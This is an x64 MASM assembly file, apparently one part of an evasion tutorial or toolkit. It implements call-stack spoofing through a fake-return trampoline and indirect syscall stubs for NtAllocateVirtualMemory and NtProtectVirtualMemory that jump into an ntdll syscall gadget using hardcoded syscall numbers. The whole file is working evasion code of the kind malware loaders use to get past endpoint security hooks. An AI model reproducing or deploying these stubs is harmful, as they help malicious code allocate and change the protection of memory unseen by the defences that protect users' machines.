; 3.2 Stack Spoofing + Indirect Syscalls helpers
; Patch()  : same spoofed-return trampoline as 3.1
; SpoofNtAllocateVirtualMemory() : custom stub using ntdll syscall;ret gadget
; SpoofNtProtectVirtualMemory()  : custom stub using ntdll syscall;ret gadget

OPTION CASEMAP:NONE

PUBLIC Patch
PUBLIC SpoofNtAllocateVirtualMemory
PUBLIC SpoofNtProtectVirtualMemory

.code

Patch PROC
    sub rsp, 100h
    mov [rsp + 8], rsi
    mov [rsp + 10h], rdi
    mov [rsp + 18h], r12

    mov r10, rcx
    mov r11d, edx
    lea r12, FixupLabel

    sub rsp, 200h
    mov [rsp], r8

    mov rcx, r9
    mov rdx, [rsp + 328h]
    mov r8,  [rsp + 330h]
    mov r9,  [rsp + 338h]

    cmp r11d, 5
    jl DoCallLabel
    mov rax, [rsp + 340h]
    mov [rsp + 28h], rax
    cmp r11d, 6
    jl DoCallLabel
    mov rax, [rsp + 348h]
    mov [rsp + 30h], rax
    cmp r11d, 7
    jl DoCallLabel
    mov rax, [rsp + 350h]
    mov [rsp + 38h], rax

DoCallLabel:
    jmp r10

FixupLabel:
    mov rsi, [rsp + 208h]
    mov rdi, [rsp + 210h]
    mov r12, [rsp + 218h]
    add rsp, 300h
    ret
Patch ENDP

; NtAllocateVirtualMemory (SSN 0x18 on Windows 10/11)
; 7th argument (SyscallGadget) sits at [rsp+38h] at stub entry
SpoofNtAllocateVirtualMemory PROC
    mov r10, rcx
    mov eax, 18h
    mov r11, [rsp + 38h]
    jmp r11
SpoofNtAllocateVirtualMemory ENDP

; NtProtectVirtualMemory (SSN 0x50 on Windows 10/11)
; 6th argument (SyscallGadget) sits at [rsp+30h] at stub entry
SpoofNtProtectVirtualMemory PROC
    mov r10, rcx
    mov eax, 50h
    mov r11, [rsp + 30h]
    jmp r11
SpoofNtProtectVirtualMemory ENDP

END
